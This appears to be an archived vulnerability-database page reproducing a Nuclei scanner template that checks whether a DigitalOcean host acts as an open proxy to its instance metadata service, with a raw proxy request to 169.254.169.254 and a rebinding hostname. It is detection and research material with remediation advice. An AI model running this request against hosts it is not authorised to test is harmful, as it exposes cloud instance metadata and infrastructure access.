---
title: 'metadata-service-digitalocean: DigitalOcean Metadata Service Check'
cve: ''
severity: 高危
type: ''
vendor: ''
product: metadata service digitalocean
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-digitalocean.yaml
biupoc_url: https://poc.biu.life/ti/4Ll-5OI7Il8UDUtPNjJBNGT3Ub2U-2aUcokO8IhUPkqBfVJ71_0Dcjzl-yWWHWlZBRdTlV31NhUoMdtmZqNXLAclggrqvZ8SISM
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-digitalocean.yaml
- https://docs.digitalocean.com/reference/api/metadata/
- https://docs.digitalocean.com/products/droplets/how-to/access-metadata/
- https://github.com/projectdiscovery/nuclei-templates
- https://ahmet.im/blog/comparison-of-instance-metadata-services/
---

# metadata-service-digitalocean: DigitalOcean Metadata Service Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4Ll-5OI7Il8UDUtPNjJBNGT3Ub2U-2aUcokO8IhUPkqBfVJ71_0Dcjzl-yWWHWlZBRdTlV31NhUoMdtmZqNXLAclggrqvZ8SISM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：metadata service digitalocean
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The DigitalOcean host is configured as a proxy which allows access to the instance metadata service. This could allow significant access to the host/infrastructure.

## PoC

```yaml
id: metadata-service-digitalocean

# This attack abuses a misconfigured proxy that allows access to the metadata
# IP or a name which resolves to the IP. A standard proxy request is made to
# the proxy using the full metadata URL, which the proxy will fulfill to its
# own metadata service.
#
# The proxy may also be vulnerable to host/port enumeration on localhost or
# inside the private network.
info:
  name: DigitalOcean Metadata Service Check
  author: sullo
  severity: critical
  description: The DigitalOcean host is configured as a proxy which allows access to the instance metadata service. This could allow significant access to the host/infrastructure.
  remediation: Disable the proxy or restrict configuration to only allow access to approved hosts/ports. Upgrade to IMDSv2 if possible.
  reference:
    - https://developers.digitalocean.com/documentation/metadata/
    - https://blog.projectdiscovery.io/abusing-reverse-proxies-metadata/
    - https://www.mcafee.com/blogs/enterprise/cloud-security/how-an-attacker-could-use-instance-metadata-to-breach-your-app-in-aws/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N
    cvss-score: 9.3
    cwe-id: CWE-441
  metadata:
    max-request: 2
  tags: exposure,config,digitalocean,proxy,misconfig,metadata,vuln

http:
  - raw:
      - |+
        GET http://{{hostval}}/metadata/v1.json HTTP/1.1
        Host: {{hostval}}

    payloads:
      hostval:
        - aws.oast.online
        - 169.254.169.254
    unsafe: true
    matchers:
      - type: word
        part: body
        words:
          - "droplet_id"
# digest: 490a00463044022032a3eb61f46d18163192c3785f47c11e5b33e62792f7e4373b37fb697918700402205365d0df105240c17b28d59b7fc691073335630e6aa9ee2d4d74a04c98bb012a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_metadata-service-digitalocean-digitalocean-metadata-service-check.yaml`](../../pocs/2025/2025_metadata-service-digitalocean-digitalocean-metadata-service-check.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-digitalocean.yaml
- https://docs.digitalocean.com/reference/api/metadata/
- https://docs.digitalocean.com/products/droplets/how-to/access-metadata/
- https://github.com/projectdiscovery/nuclei-templates
- https://ahmet.im/blog/comparison-of-instance-metadata-services/
